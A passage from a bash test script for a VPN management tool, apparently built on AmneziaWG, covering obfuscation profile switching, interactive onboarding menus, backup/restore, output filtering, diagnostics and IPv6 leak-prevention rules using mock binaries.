  echo "$dbg_out" | grep -q "Active Profile: ${exp_label}" || fail "piawg -d did not identify '${exp_label}' after -obfs $cmd_arg (got: $dbg_out)"
  if [[ "$exp_prof" == "2.0" ]]; then
    echo "$dbg_out" | grep -q "6.6.123+" || fail "piawg -d under 2.0 missing UTR 6.6.123+ compatibility note (got: $dbg_out)"
  fi
  echo "$dbg_out" | grep -q "All core checks passed!" || fail "piawg -d reported false error on valid ${exp_prof} config (got: $dbg_out)"
done

# 21d. Legacy cmd_remove writes .obfs_initialized + backup/restore preserves .obfs_initialized
LEG_DIR="$TMP_ROOT/legacy_rm"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$LEG_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_DIR="$LEG_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -a oldnode -y >/dev/null
rm -f "$LEG_DIR/.obfs_initialized"
PIAWG_DIR="$LEG_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -r oldnode -y >/dev/null
[[ -f "$LEG_DIR/.obfs_initialized" ]] || fail "cmd_remove did not create .obfs_initialized on legacy server"
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$LEG_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -bk >/dev/null
rm -f "$LEG_DIR/.obfs_initialized"
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$LEG_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -rs 1 -y >/dev/null
[[ -f "$LEG_DIR/.obfs_initialized" ]] || fail "piawg -rs did not restore .obfs_initialized from backup"

pass "[Obfuscation] Support 2.0/3.1/1.5/utr/rotate matrix, STUN I1, live reload verify, -d profiles, and .obfs_initialized backup/restore"

# 22. Phase 2: piawg -a first-time onboarding (TTY PTY), interactive piawg -obfs menu (1.5 hidden), non-TTY fallback & .obfs_initialized persistence
P2_NONTTY_DIR="$TMP_ROOT/p2_nontty"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$P2_NONTTY_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
[[ ! -f "$P2_NONTTY_DIR/.obfs_initialized" ]] || fail "fresh dir should not have .obfs_initialized"

# 22a. Non-TTY piawg -a <name> WITHOUT -y must not hang or fail on EOF, uses default 2.0, and writes .obfs_initialized
PIAWG_DIR="$P2_NONTTY_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -a nontty1 </dev/null >/dev/null
[[ -f "$P2_NONTTY_DIR/configs/nontty1.conf" ]] || fail "non-TTY piawg -a without -y did not create client"
[[ -f "$P2_NONTTY_DIR/.obfs_initialized" ]] || fail "non-TTY piawg -a did not write .obfs_initialized"
[[ "$(grep -cE '^H[1-4] = [0-9]+-[0-9]+$' "$P2_NONTTY_DIR/configs/nontty1.conf")" == "4" ]] || fail "non-TTY piawg -a did not use default 2.0 profile"

# Removing all clients keeps .obfs_initialized intact
PIAWG_DIR="$P2_NONTTY_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -r nontty1 -y >/dev/null
[[ -f "$P2_NONTTY_DIR/.obfs_initialized" ]] || fail "removing all clients deleted .obfs_initialized"

# 22b. Real-TTY piawg -a first-time onboarding: choose 3.1 -> switches & rebuilds without disconnect warning, hides 1.5
P2_PTY31_DIR="$TMP_ROOT/p2_pty31"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$P2_PTY31_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
cp "$P2_PTY31_DIR/awg0.conf" "$OBFS_LIVE_CONF"
rm -f "$OBFS_LOCK_SEEN"

pty31_out=$(
  PATH="$OBFS_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" OBFS_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
  OBFS_LOCK_SEEN="$OBFS_LOCK_SEEN" PIAWG_RELOAD_LOCK="$OBFS_RELOAD_LOCK" PIAWG_TEST_DOCKER=1 \
  PIAWG_SKIP_SYNC=0 PIAWG_DIR="$P2_PTY31_DIR" REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$OBFS_BIN/awg-quick" \
  run_pty 10 "n|2|n" "$PIAWG_BIN" -a pty31
)
echo "$pty31_out" | grep -q "Allow full LAN access?" || fail "PTY piawg -a did not prompt for full LAN access when default=deny"
echo "$pty31_out" | grep -q "First-Time Obfuscation Profile Setup" || fail "PTY piawg -a did not show first-time setup menu"
echo "$pty31_out" | grep -q "6.6.123+" || fail "PTY piawg -a menu missing 6.6.123+ UTR note for 2.0"
echo "$pty31_out" | grep -q "piawg -obfs" || fail "PTY piawg -a menu missing piawg -obfs tip"
! echo "$pty31_out" | grep -qE "3\) utr|1\.5" || fail "PTY piawg -a menu leaked hidden utr or 1.5 option"
! echo "$pty31_out" | grep -q "IMMEDIATELY disconnect" || fail "PTY piawg -a 0-client switch showed disconnect warning"
grep -q "down" "$OBFS_LOCK_SEEN" && grep -q "up" "$OBFS_LOCK_SEEN" || fail "PTY piawg -a choosing 3.1 did not rebuild interface"
[[ -f "$P2_PTY31_DIR/.obfs_initialized" ]] || fail "PTY piawg -a choosing 3.1 did not write .obfs_initialized"
grep -q "^HeaderProtectionKey = MOCK_HPK_" "$P2_PTY31_DIR/configs/pty31.conf" || fail "PTY piawg -a client did not get 3.1 HeaderProtectionKey"

# 22c. Real-TTY piawg -a first-time onboarding: press Enter -> keeps 2.0 WITHOUT rebuilding interface
P2_PTY20_DIR="$TMP_ROOT/p2_pty20"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$P2_PTY20_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
cp "$P2_PTY20_DIR/awg0.conf" "$OBFS_LIVE_CONF"
rm -f "$OBFS_LOCK_SEEN"

pty20_out=$(
  PATH="$OBFS_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" OBFS_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
  OBFS_LOCK_SEEN="$OBFS_LOCK_SEEN" PIAWG_RELOAD_LOCK="$OBFS_RELOAD_LOCK" PIAWG_TEST_DOCKER=1 \
  PIAWG_SKIP_SYNC=0 PIAWG_DIR="$P2_PTY20_DIR" REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$OBFS_BIN/awg-quick" \
  run_pty 10 "||n" "$PIAWG_BIN" -a pty20
)
echo "$pty20_out" | grep -q "First-Time Obfuscation Profile Setup" || fail "PTY piawg -a (Enter) did not show first-time setup menu"
[[ ! -f "$OBFS_LOCK_SEEN" ]] || fail "PTY piawg -a (Enter keeping 2.0) unexpectedly rebuilt interface"
[[ -f "$P2_PTY20_DIR/.obfs_initialized" ]] || fail "PTY piawg -a (Enter) did not write .obfs_initialized"
[[ "$(grep -cE '^H[1-4] = [0-9]+-[0-9]+$' "$P2_PTY20_DIR/configs/pty20.conf")" == "4" ]] || fail "PTY piawg -a (Enter) did not keep 2.0 profile"

# Delete all clients -> re-running piawg -a in real PTY must NOT ask protocol again
PIAWG_DIR="$P2_PTY20_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -r pty20 -y >/dev/null
pty_repeat_out=$(
  PIAWG_DIR="$P2_PTY20_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" \
  run_pty 10 "n|n" "$PIAWG_BIN" -a pty_second
)
! echo "$pty_repeat_out" | grep -q "First-Time Obfuscation Profile Setup" || fail "PTY piawg -a re-prompted after deleting all clients despite .obfs_initialized"
[[ -f "$P2_PTY20_DIR/configs/pty_second.conf" ]] || fail "PTY second client not created"

# 22d. Real-TTY piawg -a after piawg -obfs 3.1 -y does NOT prompt again and inherits 3.1
P2_AFTER_OBFS_DIR="$TMP_ROOT/p2_after_obfs"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$P2_AFTER_OBFS_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$P2_AFTER_OBFS_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -obfs 3.1 -y >/dev/null
pty_after_out=$(
  PIAWG_DIR="$P2_AFTER_OBFS_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" \
  run_pty 10 "n|n" "$PIAWG_BIN" -a after31
)
! echo "$pty_after_out" | grep -q "First-Time Obfuscation Profile Setup" || fail "PTY piawg -a prompted after piawg -obfs 3.1 -y"
grep -q "^HeaderProtectionKey = MOCK_HPK_" "$P2_AFTER_OBFS_DIR/configs/after31.conf" || fail "PTY piawg -a after -obfs 3.1 did not inherit 3.1"

# 22e. Real-TTY interactive piawg -obfs menu hides utr & 1.5, notes UTR 6.6.123+ on 2.0, warns on existing clients, and switches cleanly
obfs_cancel_out=$(
  PIAWG_DIR="$P2_PTY20_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" \
  run_pty 10 "" "$PIAWG_BIN" -obfs
)
echo "$obfs_cancel_out" | grep -q "1) 2.0" && echo "$obfs_cancel_out" | grep -q "2) 3.1" && echo "$obfs_cancel_out" | grep -q "3) rotate" || fail "interactive piawg -obfs menu missing expected 3 options"
echo "$obfs_cancel_out" | grep -q "6.6.123+" || fail "interactive piawg -obfs menu missing 6.6.123+ UTR note"
echo "$obfs_cancel_out" | grep -q "(1-3, Enter to cancel): " || fail "interactive piawg -obfs menu missing parenthesized 'Enter to cancel' prompt"
echo "$obfs_cancel_out" | grep -q "Operation cancelled" || fail "interactive piawg -obfs empty Enter did not cancel cleanly"
! echo "$obfs_cancel_out" | grep -qE "3\) utr|1\.5" || fail "interactive piawg -obfs menu leaked hidden utr or 1.5 option"
obfs_q_rc=0
obfs_q_out=$(
  PIAWG_DIR="$P2_PTY20_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" \
  run_pty 10 "q|" "$PIAWG_BIN" -obfs 2>&1
) || obfs_q_rc=$?
(( obfs_q_rc == 0 )) || fail "interactive piawg -obfs 'q' retry + empty Enter did not cancel cleanly (rc=$obfs_q_rc)"
echo "$obfs_q_out" | grep -q "Invalid selection" || fail "interactive piawg -obfs 'q' did not report Invalid selection"
echo "$obfs_q_out" | grep -q "Operation cancelled" || fail "interactive piawg -obfs did not re-prompt and cancel after 'q'"

obfs_31_out=$(
  PIAWG_TEST_DOCKER=1 PIAWG_DIR="$P2_PTY20_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" \
  run_pty 10 "2|y" "$PIAWG_BIN" -obfs
)
echo "$obfs_31_out" | grep -q "IMMEDIATELY disconnect" || fail "interactive piawg -obfs did not show disconnect warning when clients exist"
grep -q "^HeaderProtectionKey = MOCK_HPK_" "$P2_PTY20_DIR/awg0.conf" || fail "interactive piawg -obfs option 2 did not switch to 3.1"
grep -q "^HeaderProtectionKey = MOCK_HPK_" "$P2_PTY20_DIR/configs/pty_second.conf" || fail "interactive piawg -obfs option 2 did not sync 3.1 to client"
grep -q "^ContentPaddingAddition = 10-100$" "$P2_PTY20_DIR/awg0.conf" || fail "interactive piawg -obfs 3.1 did not preserve ContentPaddingAddition = 10-100"

# CLI-only utr switching still works cleanly when invoked explicitly
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$P2_PTY20_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -obfs utr -y >/dev/null
[[ "$(grep -cE '^H[1-4] = [0-9]+$' "$P2_PTY20_DIR/awg0.conf")" == "4" ]] || fail "CLI piawg -obfs utr did not switch server to utr"
[[ "$(grep -cE '^H[1-4] = [0-9]+$' "$P2_PTY20_DIR/configs/pty_second.conf")" == "4" ]] || fail "CLI piawg -obfs utr did not sync utr to client"

pass "[Obfuscation/PTY] Run first-time onboarding, interactive -obfs menu, CLI-only utr, non-TTY fallback, and .obfs_initialized persistence"

# 23. rebuild_awg_iface awg-quick output filter: hides userspace-fallback boilerplate while preserving real errors & exit codes
FILTER_OBFS_QUICK="$TMP_ROOT/mock_obfs_quick_filter"
cat << 'EOF' > "$FILTER_OBFS_QUICK"
#!/bin/bash
action="${1:-}"
target="${2:-}"
if [[ -f "$OBFS_RELOAD_LOCK" ]]; then
  echo "$action" >> "$OBFS_LOCK_SEEN"
fi
cat << 'OUT' >&2
[#] ip link add awg0 type amneziawg
Error: Unknown device type.
[!] Missing WireGuard (Amnezia VPN) kernel module. Falling back to slow userspace implementation.
[#] amneziawg-go awg0
┌──────────────────────────────────────────────────────────────┐
│       Running amneziawg-go is not required because this      │
└──────────────────────────────────────────────────────────────┘
[#] awg setconf awg0 /dev/fd/63
[#] ip link set mtu 1280 up dev awg0
OUT
case "$action" in
  down)
    rm -f "$OBFS_LIVE_CONF"
    exit 0
    ;;
  up)
    if [[ "${MOCK_QUICK_FAIL:-0}" == "1" ]]; then
      echo "REAL_ERROR: invalid PostUp rule on obfs rebuild" >&2
      exit 2
    fi
    cp "$target" "$OBFS_LIVE_CONF"
    if [[ -n "${MOCK_BG_PIDFILE:-}" ]]; then
      # Simulate amneziawg-go background daemon and verify stdin is detached from PTY
      [[ ! -t 0 ]] && echo "stdin_not_tty" > "${MOCK_BG_PIDFILE}.tty"
      (sleep 30) </dev/null >/dev/null 2>&1 &
      echo "$!" > "$MOCK_BG_PIDFILE"
    fi
    exit 0
    ;;
  *)
    exit 1
    ;;
esac
EOF
chmod +x "$FILTER_OBFS_QUICK"

FLT_DIR="$TMP_ROOT/obfs_filter_test"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$FLT_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
cp "$FLT_DIR/awg0.conf" "$OBFS_LIVE_CONF"
rm -f "$OBFS_LOCK_SEEN"

flt_ok_out=$(
  PATH="$OBFS_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" OBFS_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
  OBFS_LOCK_SEEN="$OBFS_LOCK_SEEN" PIAWG_RELOAD_LOCK="$OBFS_RELOAD_LOCK" PIAWG_TEST_DOCKER=1 \
  PIAWG_SKIP_SYNC=0 PIAWG_DIR="$FLT_DIR" REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$FILTER_OBFS_QUICK" \
  "$PIAWG_BIN" -obfs 3.1 -y 2>&1
)
! echo "$flt_ok_out" | grep -q "Unknown device type" || fail "rebuild_awg_iface filter leaked 'Unknown device type'"
! echo "$flt_ok_out" | grep -q "Missing WireGuard" || fail "rebuild_awg_iface filter leaked kmod warning"
! echo "$flt_ok_out" | grep -q "Running amneziawg-go is not required" || fail "rebuild_awg_iface filter leaked amneziawg-go box"
echo "$flt_ok_out" | grep -q "\[#\] amneziawg-go awg0" || fail "rebuild_awg_iface filter stripped legitimate amneziawg-go line"
echo "$flt_ok_out" | grep -q "ip link set mtu 1280 up dev awg0" || fail "rebuild_awg_iface filter stripped legitimate ip link line"

flt_fail_rc=0
flt_fail_out=$(
  MOCK_QUICK_FAIL=1 PATH="$OBFS_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" OBFS_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
  OBFS_LOCK_SEEN="$OBFS_LOCK_SEEN" PIAWG_RELOAD_LOCK="$OBFS_RELOAD_LOCK" PIAWG_TEST_DOCKER=1 \
  PIAWG_SKIP_SYNC=0 PIAWG_DIR="$FLT_DIR" REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$FILTER_OBFS_QUICK" \
  "$PIAWG_BIN" -obfs 2.0 -y 2>&1
) || flt_fail_rc=$?
(( flt_fail_rc != 0 )) || fail "rebuild_awg_iface did not propagate awg-quick up failure"
echo "$flt_fail_out" | grep -q "REAL_ERROR: invalid PostUp rule on obfs rebuild" || fail "rebuild_awg_iface hid real awg-quick error"
echo "$flt_fail_out" | grep -q "piawg -rs" || fail "rebuild_awg_iface failure missing piawg -rs restore hint"
[[ ! -f "$OBFS_RELOAD_LOCK" ]] || fail "rebuild_awg_iface failure left reload lock behind"

# Verify background daemon spawned by awg-quick up inside a real PTY survives PTY close (setsid + SIGHUP immunity)
BG_PIDFILE="$TMP_ROOT/mock_awg_bg.pid"
rm -f "$BG_PIDFILE" "${BG_PIDFILE}.tty"
PATH="$OBFS_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" OBFS_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
  OBFS_LOCK_SEEN="$OBFS_LOCK_SEEN" PIAWG_RELOAD_LOCK="$OBFS_RELOAD_LOCK" PIAWG_TEST_DOCKER=1 \
  PIAWG_SKIP_SYNC=0 PIAWG_DIR="$FLT_DIR" REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$FILTER_OBFS_QUICK" \
  MOCK_BG_PIDFILE="$BG_PIDFILE" \
  run_pty 10 "__NONE__" "$PIAWG_BIN" -obfs 3.1 -y >/dev/null
[[ -f "${BG_PIDFILE}.tty" ]] || fail "awg-quick up inherited PTY stdin"
bg_pid=$(cat "$BG_PIDFILE" 2>/dev/null || true)
[[ -n "$bg_pid" ]] || fail "mock background daemon pid missing"
sleep 0.3
if ! kill -0 "$bg_pid" 2>/dev/null; then
  fail "background daemon spawned by awg-quick up died after PTY closed (SIGHUP/setsid failure)"
fi
kill "$bg_pid" 2>/dev/null || true
pass "[Reload] Isolate PTY/SIGHUP via setsid, filter userspace boilerplate, and preserve real errors"

# 24. Obfuscation: Jmin/Jmax bounds verification across repeated runs (50 iterations) for all profiles + entrypoint.sh
python3 - "$PIAWG_BIN" "$ENTRYPOINT_BIN" "$OBFS_BIN/awg" << 'PY'
import re, subprocess, sys

piawg_bin, entrypoint_bin, mock_awg = sys.argv[1], sys.argv[2], sys.argv[3]

def extract_func(path, name):
    with open(path, "r", encoding="utf-8") as f:
        lines = f.readlines()
    out, capturing = [], False
    for line in lines:
        if re.match(rf"^{re.escape(name)}\(\)\s*\{{", line):
            capturing = True
        if capturing:
            out.append(line)
            if line.strip() == "}":
                break
    assert out, f"Function {name} not found in {path}"
    return "".join(out)

piawg_fn = extract_func(piawg_bin, "generate_profile_obfs_params")
entry_fn = extract_func(entrypoint_bin, "generate_obfs_params")

def check_j_bounds(output, label):
    vals = {}
    for line in output.splitlines():
        m = re.match(r"^(Jmin|Jmax)\s*=\s*(\d+)\s*$", line.strip())
        if m:
            vals[m.group(1)] = int(m.group(2))
    assert "Jmin" in vals and "Jmax" in vals, f"{label}: missing Jmin/Jmax in output"
    jmin, jmax = vals["Jmin"], vals["Jmax"]
    assert 10 <= jmin <= 50, f"{label}: Jmin={jmin} out of 10..50"
    assert jmin + 10 <= jmax <= 120, f"{label}: Jmax={jmax} out of ({jmin}+10)..120"
    assert jmin < jmax, f"{label}: Jmin={jmin} not strictly < Jmax={jmax}"

# 50 iterations per profile in bin/piawg
for prof in ("2.0", "3.1", "utr", "1.5"):
    script = f'REAL_AWG="{mock_awg}"\nerr() {{ echo "$*" >&2; }}\n{piawg_fn}\nfor _i in $(seq 1 50); do generate_profile_obfs_params "{prof}"; echo "---"; done\n'
    res = subprocess.run(["bash", "-c", script], capture_output=True, text=True, check=True)
    blocks = [b for b in res.stdout.split("---\n") if b.strip()]
    assert len(blocks) == 50, f"piawg {prof}: expected 50 blocks, got {len(blocks)}"
    for idx, blk in enumerate(blocks):
        check_j_bounds(blk, f"piawg/{prof}#{idx+1}")

# 50 iterations in docker/entrypoint.sh
entry_script = f'{entry_fn}\nfor _i in $(seq 1 50); do generate_obfs_params; echo "---"; done\n'
res = subprocess.run(["bash", "-c", entry_script], capture_output=True, text=True, check=True)
blocks = [b for b in res.stdout.split("---\n") if b.strip()]
assert len(blocks) == 50, f"entrypoint: expected 50 blocks, got {len(blocks)}"
for idx, blk in enumerate(blocks):
    check_j_bounds(blk, f"entrypoint#{idx+1}")
PY
pass "[Obfuscation] Keep Jmin/Jmax within bounds across 50 iterations for all profiles and entrypoint"

# 25. Restore: cross-profile warning & need_restart=1 preservation (no rebuild_awg_iface)
RS_PROF_DIR="$TMP_ROOT/restore_prof_warn"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$RS_PROF_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
cp "$RS_PROF_DIR/awg0.conf" "$OBFS_LIVE_CONF"
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$RS_PROF_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -bk >/dev/null
bk_20_file=$(find "$RS_PROF_DIR/backups" -maxdepth 1 -type f -name 'piawg-backup-*.tgz' | head -n 1)
[[ -n "$bk_20_file" ]] || fail "failed to create initial 2.0 backup for cross-profile restore test"
bk_20_name=$(basename "$bk_20_file")

# Switch live config from 2.0 -> 3.1
PATH="$OBFS_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" OBFS_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
  OBFS_LOCK_SEEN="$OBFS_LOCK_SEEN" PIAWG_RELOAD_LOCK="$OBFS_RELOAD_LOCK" PIAWG_TEST_DOCKER=1 \
  PIAWG_SKIP_SYNC=0 PIAWG_DIR="$RS_PROF_DIR" REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$OBFS_BIN/awg-quick" \
  "$PIAWG_BIN" -obfs 3.1 -y >/dev/null

# Sentinel awg-quick to prove cmd_restore does NOT invoke rebuild_awg_iface
NO_REBUILD_QUICK="$TMP_ROOT/no_rebuild_awg_quick"
cat > "$NO_REBUILD_QUICK" << 'EOF'
#!/usr/bin/env bash
echo "UNEXPECTED_AWG_QUICK_CALL" >&2
exit 99
EOF
chmod +x "$NO_REBUILD_QUICK"

rs_cross_out=$(
  PIAWG_TEST_DOCKER=1 PIAWG_DIR="$RS_PROF_DIR" PIAWG_SKIP_SYNC=1 \
  REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$NO_REBUILD_QUICK" \
  "$PIAWG_BIN" -rs "$bk_20_name" -y 2>&1
)
echo "$rs_cross_out" | grep -q "WARNING: Obfuscation profile will change: 3.1 -> 2.0" || fail "cmd_restore missing cross-profile warning (got: $rs_cross_out)"
echo "$rs_cross_out" | grep -q "container/service restart required to apply all changes" || fail "cmd_restore did not preserve need_restart=1 warning (got: $rs_cross_out)"
echo "$rs_cross_out" | grep -q "piawg -obfs" || fail "cmd_restore missing post-restore piawg -obfs reminder (got: $rs_cross_out)"
! echo "$rs_cross_out" | grep -q "UNEXPECTED_AWG_QUICK_CALL" || fail "cmd_restore unexpectedly called awg-quick/rebuild_awg_iface"

# Same-profile restore (2.0 -> 2.0) must NOT print cross-profile warning
rs_same_out=$(
  PIAWG_TEST_DOCKER=1 PIAWG_DIR="$RS_PROF_DIR" PIAWG_SKIP_SYNC=1 \
  REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$NO_REBUILD_QUICK" \
  "$PIAWG_BIN" -rs "$bk_20_name" -y 2>&1
)
! echo "$rs_same_out" | grep -q "Obfuscation profile will change" || fail "cmd_restore printed spurious cross-profile warning on same-profile restore"
pass "[Restore] Emit cross-profile warning (3.1 -> 2.0), piawg -obfs note, and preserve need_restart=1 flow"

# 26. Diagnostics: Docker mode requires amneziawg-go and rejects host kernel module fallback
DBG_KMOD_BIN="$TMP_ROOT/dbg_kmod_bin"
mkdir -p "$DBG_KMOD_BIN"
cp "$OBFS_BIN/awg" "$OBFS_BIN/ip" "$OBFS_BIN/iptables" "$OBFS_BIN/ss" "$OBFS_BIN/sysctl" "$OBFS_BIN/systemctl" "$DBG_KMOD_BIN/"
cat > "$DBG_KMOD_BIN/pgrep" << 'EOF'
#!/bin/bash
exit 1
EOF
cat > "$DBG_KMOD_BIN/lsmod" << 'EOF'
#!/bin/bash
echo "Module                  Size  Used by"
echo "amneziawg             123456  0"
EOF
chmod +x "$DBG_KMOD_BIN/pgrep" "$DBG_KMOD_BIN/lsmod"
cp "$RS_PROF_DIR/awg0.conf" "$OBFS_LIVE_CONF"

dbg_docker_rc=0
dbg_docker_out=$(
  PATH="$DBG_KMOD_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" PIAWG_TEST_DOCKER=1 \
  PIAWG_DIR="$RS_PROF_DIR" REAL_AWG="$DBG_KMOD_BIN/awg" "$PIAWG_BIN" -d 2>&1
) || dbg_docker_rc=$?
(( dbg_docker_rc != 0 )) || fail "cmd_debug in Docker mode passed without amneziawg-go process (got: $dbg_docker_out)"
echo "$dbg_docker_out" | grep -q "amneziawg-go (awg0) userspace process is not running" || fail "cmd_debug in Docker mode missing amneziawg-go FAIL line (got: $dbg_docker_out)"
! echo "$dbg_docker_out" | grep -q "amneziawg kernel module is loaded" || fail "cmd_debug in Docker mode accepted host kernel module fallback"

dbg_host_out=$(
  PATH="$DBG_KMOD_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" \
  PIAWG_DIR="$RS_PROF_DIR" REAL_AWG="$DBG_KMOD_BIN/awg" "$PIAWG_BIN" -d 2>&1
)
echo "$dbg_host_out" | grep -q "amneziawg kernel module is loaded" || fail "cmd_debug on native host did not accept amneziawg kernel module (got: $dbg_host_out)"
echo "$dbg_host_out" | grep -q "All core checks passed!" || fail "cmd_debug on native host failed with kernel module loaded (got: $dbg_host_out)"
pass "[Diagnostics] Require amneziawg-go in Docker mode and accept kernel module on native host"

# 27. IPv6: leak prevention (ULA + ip6tables FORWARD REJECT, auto-probe, -ipv4 only, dual-stack, backup/restore & fallbacks)
V6_DIR="$TMP_ROOT/ipv6_block_test"
V6_PROC="$TMP_ROOT/mock_proc_v6"
V6_BIN="$TMP_ROOT/mock_v6_bin"
mkdir -p "$V6_PROC" "$V6_BIN"
echo "0" > "$V6_PROC/disable_ipv6"
echo "1" > "$V6_PROC/forwarding"
cat > "$V6_BIN/ip6tables" << 'EOF'
#!/bin/bash
if [[ "${MOCK_V6_NO_REJECT:-0}" == "1" && "$*" == *"REJECT"* ]]; then
  exit 2
fi
if [[ "${MOCK_V6_FAIL:-0}" == "1" ]]; then
  exit 1
fi
exit 0
EOF
chmod +x "$V6_BIN/ip6tables"

v6_init_out=$(
  PATH="$V6_BIN:$PATH" \
  PIAWG_PROC_IPV6_DIR="$V6_PROC" \
  PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$V6_DIR" \
  PIAWG_HOST="vpn.example.com" \
  PIAWG_SUBNET="10.8.1" \
  PIAWG_MTU="1280" \
  PIAWG_IPV6_BLOCK="1" \
  REAL_AWG="$MOCK_AWG" \
    "$ENTRYPOINT_BIN" 2>&1
)
echo "$v6_init_out" | grep -q "IPv6 leak prevention active (ULA: fd00:10:8:1::/64" || fail "entrypoint did not activate IPv6 leak prevention (got: $v6_init_out)"
grep -q "^Address = 10.8.1.1/24, fd00:10:8:1::1/64$" "$V6_DIR/awg0.conf" || fail "awg0.conf missing server ULA address"
grep -q "^PostUp = ip6tables -w 5 -C FORWARD -i %i -j REJECT --reject-with icmp6-adm-prohibited 2>/dev/null || ip6tables -w 5 -I FORWARD 1 -i %i -j REJECT --reject-with icmp6-adm-prohibited$" "$V6_DIR/awg0.conf" || fail "awg0.conf missing idempotent ip6tables FORWARD REJECT PostUp"
grep -q "^PostDown = while ip6tables -w 5 -D FORWARD -i %i -j REJECT --reject-with icmp6-adm-prohibited 2>/dev/null; do :; done$" "$V6_DIR/awg0.conf" || fail "awg0.conf missing idempotent ip6tables FORWARD REJECT PostDown"
grep -q '^PIAWG_IPV6_BLOCK="1"$' "$V6_DIR/setupVars.conf" || fail "setupVars.conf missing PIAWG_IPV6_BLOCK=1"

# Default peer gets ULA /128 + ::/0
PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -a v6peer -y >/dev/null
grep -q "^Address = 10.8.1.2/32, fd00:10:8:1::2/128$" "$V6_DIR/configs/v6peer.conf" || fail "v6peer.conf missing client ULA /128"
grep -q "^AllowedIPs = 0.0.0.0/0, ::/0$" "$V6_DIR/configs/v6peer.conf" || fail "v6peer.conf missing ::/0 in AllowedIPs"
grep -q "^AllowedIPs = 10.8.1.2/32, fd00:10:8:1::2/128$" "$V6_DIR/awg0.conf" || fail "server awg0.conf missing v6peer ULA /128"

# -ipv4 peer coexists without IPv6, and --ipv4 is rejected
PIAWG_DIR="$V6_DIR" "$PIAWG_BIN" -a v4peer -ipv4 -y >/dev/null
grep -q "^Address = 10.8.1.3/32$" "$V6_DIR/configs/v4peer.conf" || fail "v4peer.conf (-ipv4) should be IPv4-only Address"
